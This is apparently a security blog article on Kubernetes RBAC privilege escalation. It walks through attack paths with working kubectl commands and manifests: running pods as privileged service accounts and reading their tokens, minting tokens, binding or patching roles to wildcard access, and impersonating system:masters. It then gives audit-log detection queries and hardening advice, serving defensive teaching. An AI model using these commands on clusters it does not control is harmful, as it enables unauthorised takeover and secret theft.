---
title: "Kubernetes RBAC Privilege Escalation: Practical Attack Paths and Hardening"
description: "A hands-on guide to abusing Kubernetes Role, ClusterRole, binding, and service account permissions to escalate privileges, with concrete detection queries and least-privilege hardening patterns."
pubDate: 2026-11-29
tags:
  - "Kubernetes"
  - "RBAC"
  - "Privilege Escalation"
  - "Cloud Security"
  - "Container Security"
---

## Introduction

Kubernetes Role-Based Access Control (RBAC) is the default authorization mechanism for API requests. It is flexible, additive, and easy to misconfigure. A small permission such as creating pods in one namespace can become cluster-wide compromise if that permission allows an attacker to run as a privileged service account, read secrets, or bind a stronger role. RBAC is therefore not just an administrative concern; it is an attack surface.

This article assumes an attacker already has a valid Kubernetes identity. That identity might come from a stolen kubeconfig, a leaked service account token, a compromised CI job, or a limited user account. We focus on built-in Kubernetes primitives: Roles, ClusterRoles, bindings, service accounts, and sensitive subresources. The examples assume RBAC is enabled, which is the default in modern clusters. They do not claim that every path works everywhere: admission controllers, audit policy, custom controllers, and cluster version can change the outcome. Validate any technique in a lab before relying on it.

## Core Concepts

### RBAC objects and verbs

Kubernetes RBAC has four main API objects. A Role defines permissions inside a namespace. A ClusterRole defines cluster-scoped permissions or reusable namespace permissions. A RoleBinding grants a Role or ClusterRole to subjects inside a namespace. A ClusterRoleBinding grants a ClusterRole cluster-wide. Subjects can be users, groups, or service accounts.

Rules contain verbs, resources, API groups, and optional resource names or non-resource URLs. Common verbs include `get`, `list`, `watch`, `create`, `update`, `patch`, `delete`, and `deletecollection`. Kubernetes also defines security-sensitive verbs such as `impersonate`, `bind`, and `escalate`. Subresources matter: permission to get `pods` does not automatically grant permission to create `pods/exec` or `serviceaccounts/token`.

RBAC is additive. There is no deny rule. If any binding grants a permission, the subject has it. This makes over-broad bindings dangerous because a single stale or excessive grant can silently expand access.

### Service accounts and tokens

Every pod runs as a service account unless configured otherwise. By default, many workloads use the namespace default service account, and Kubernetes historically automounted a token into the pod. Modern clusters can use projected tokens with audience and expiry controls, but legacy long-lived Secret-based tokens still exist in some environments. If an attacker can read a service account token Secret, mint a token through the TokenRequest API, or create a pod that runs as a privileged service account, they can act as that identity against the API server.

### The authorization boundary

Escalation usually means obtaining permissions the attacker did not initially have. Kubernetes includes guardrails: to create or update a RoleBinding or ClusterRoleBinding that grants permissions you do not already have, you generally need the `bind` verb on the referenced Role or ClusterRole. To modify a Role or ClusterRole to include permissions beyond your own, you generally need the `escalate` verb. These guardrails apply to the RBAC API. They do not necessarily prevent workload-based escalation, such as creating a pod that runs as a more privileged service account.

## Practical Walkthrough

Start by enumerating your identity and permissions. The following command shows what the current user or service account can do:

```bash
kubectl auth can-i --list
```

To test another identity, use impersonation only if allowed, or run from a pod using that service account.

```bash
kubectl auth can-i create pods --as=system:serviceaccount:dev:builder -n dev
```

### 1. Pod creation and service account abuse

If you can create pods in a namespace and choose `serviceAccountName`, you may be able to run workload code as a stronger identity. First, list service accounts and look for bindings:

```bash
kubectl get serviceaccounts -n dev
kubectl get rolebindings,clusterrolebindings -A -o wide | grep -i dev
```

A minimal pod can reference another service account:

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: sa-test
  namespace: dev
spec:
  serviceAccountName: privileged-sa
  containers:
  - name: shell
    image: busybox:1.36
    command: ['sh', '-c', 'sleep 3600']
```

After the pod starts, exec into it and query the API server. The pod receives the token for `privileged-sa` if automounting is enabled and admission allows the request:

```bash
kubectl exec -it -n dev sa-test -- sh
# inside the pod:
cat /var/run/secrets/kubernetes.io/serviceaccount/token
```

Even a non-privileged pod is dangerous here: the attacker does not need host access if the service account itself has powerful RBAC permissions. If the namespace uses Pod Security Standards restricted mode, privileged pods and hostPath mounts may be blocked, but service account selection might still be allowed unless additional policy restricts it.

### 2. Secrets and token minting

Permission to read Secrets in a namespace can expose service account tokens, registry credentials, API keys, and application secrets. In clusters that still create long-lived service account token Secrets, this can directly yield an identity. In newer clusters, the attacker may instead target the TokenRequest subresource:

```bash
kubectl create token privileged-sa -n dev
```

This succeeds only if the caller can create `serviceaccounts/token` for that service account. That permission is easy to overlook because it is a subresource, not a normal service account read.

### 3. Binding and escalated roles

A common misconfiguration is granting developers permission to create RoleBindings in their namespace without restricting which roles they can bind. If the attacker has `bind` on a powerful ClusterRole, they can bind it into their namespace:

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata:
  name: dev-admin
  namespace: dev
subjects:
- kind: ServiceAccount
  name: builder
  namespace: dev
roleRef:
  kind: ClusterRole
  name: namespace-admin
  apiGroup: rbac.authorization.k8s.io
```

Without `bind` on `namespace-admin`, the API server should reject this if it would grant permissions the attacker does not already hold. The guardrail depends on the exact permissions and Kubernetes version, so test it rather than assuming.

Another path is the `escalate` verb on Roles. If an attacker can update a Role they are already bound to, and they have `escalate`, they can add wildcard permissions:

```bash
kubectl patch role developer -n dev --type=json -p='[{"op":"add","path":"/rules/-","value":{"apiGroups":["*"],"resources":["*"],"verbs":["*"]}}]'
```

This patched Role then grants broad access to every subject already bound to it. The exact JSON patch must match the existing rules array; the principle is that `escalate` turns a role-editing permission into a privilege escalation primitive.

### 4. Impersonation

If an attacker can impersonate users, groups, or service accounts, they can adopt a stronger identity. The `system:masters` group is bound to cluster-admin by default in many clusters, so impersonating that group is especially dangerous:

```bash
kubectl auth can-i impersonate groups
kubectl --as=system:serviceaccount:dev:builder --as-group=system:masters get secrets -A
```

The first command checks whether impersonation is allowed. The second attempts to act as a service account while adding the privileged group. If the API server accepts it, RBAC checks apply to the impersonated identity. Detection must therefore include impersonation events, not only the actions performed afterward.

### 5. Exec into existing pods

Permission to create `pods/exec` and read pods can let an attacker enter a running workload that already uses a privileged service account. This is often easier than creating a new pod because it avoids pod security admission checks:

```bash
kubectl get pods -n dev
kubectl exec -it -n dev existing-pod -- sh
```

From inside the pod, the attacker can read the mounted token and call the API server. The impact depends entirely on the service account permissions and network access.

## Security Implications

These techniques matter because Kubernetes permissions compose. A user who can create pods, create RoleBindings, mint service account tokens, or exec into workloads may be able to move from a single namespace to cluster-wide control. The blast radius can include secret exfiltration, workload persistence, lateral movement to cloud metadata services, and deletion or ransomware-style disruption.

Detection is challenging because the same API calls are used by legitimate automation. Audit logs are essential. The following queries assume JSON audit logs with standard Kubernetes audit fields. Adjust field names for your logging pipeline.

Alert on pod creation that selects a non-default service account:

```bash
jq -r 'select(.verb=="create" and .objectRef.resource=="pods") | [.requestReceivedTimestamp, .user.username, .objectRef.namespace, .requestObject.spec.serviceAccountName] | @tsv' audit.log
```

Alert on RoleBinding and ClusterRoleBinding creation:

```bash
jq -r 'select(.verb=="create" and (.objectRef.resource=="rolebindings" or .objectRef.resource=="clusterrolebindings")) | [.requestReceivedTimestamp, .user.username, .objectRef.namespace, .objectRef.name, .requestObject.roleRef.name] | @tsv' audit.log
```

Alert on service account token creation:

```bash
jq -r 'select(.verb=="create" and .objectRef.resource=="serviceaccounts" and .objectRef.subresource=="token") | [.requestReceivedTimestamp, .user.username, .objectRef.namespace, .objectRef.name] | @tsv' audit.log
```

Alert on impersonation:

```bash
jq -r 'select(.verb=="impersonate") | [.requestReceivedTimestamp, .user.username, .impersonatedUser.username, .impersonatedUser.groups] | @tsv' audit.log
```

These queries are starting points. A real detection program should baseline normal automation, correlate identity and namespace, and alert on sensitive verbs such as `bind`, `escalate`, and `impersonate`.

## Defensive Considerations

Apply least privilege to RBAC itself. Avoid wildcard rules, avoid binding application service accounts to cluster-admin, and prefer namespace-scoped Roles over ClusterRoles where possible. Restrict dangerous verbs and resources: `bind`, `escalate`, `impersonate`, `create` on RoleBindings and ClusterRoleBindings, `create` on `serviceaccounts/token`, `create` on pods, `create` on `pods/exec`, and broad read access to Secrets.

Harden service accounts. Disable automatic token mounting when it is not needed with `automountServiceAccountToken: false`, create dedicated service accounts per workload, and avoid granting permissions to the default service account. Prefer short-lived projected tokens with explicit audiences over legacy Secret-based tokens.

Use admission control as a second layer. Pod Security Standards can block privileged pods, hostPath mounts, and host networking. Policy engines such as OPA Gatekeeper, Kyverno, or ValidatingAdmissionPolicy can restrict which service accounts a pod may use and prevent risky pod specs. Admission policy is not a substitute for RBAC, but it reduces the impact of pod-creation permissions.

Enable audit logging and monitor sensitive API calls. Review bindings regularly with `kubectl get rolebindings,clusterrolebindings -A -o wide`. Tools such as `kubectl-who-can` and `rakkess` can help visualize access, but they are only aids; the authoritative check is `kubectl auth can-i`. Remove stale bindings, especially those that grant cluster-admin or secret access.

## Conclusion

Kubernetes RBAC privilege escalation is rarely a single exotic bug. It is usually a composition problem: a user can create pods, mint service account tokens, bind a role, edit a role with `escalate`, or impersonate a privileged group. Defenders should treat pod creation, service account token issuance, role binding, impersonation, and exec permissions as sensitive capabilities, not routine developer rights. Least privilege, admission control, service account hardening, and audit detection together reduce the chance that a small permission becomes cluster compromise.
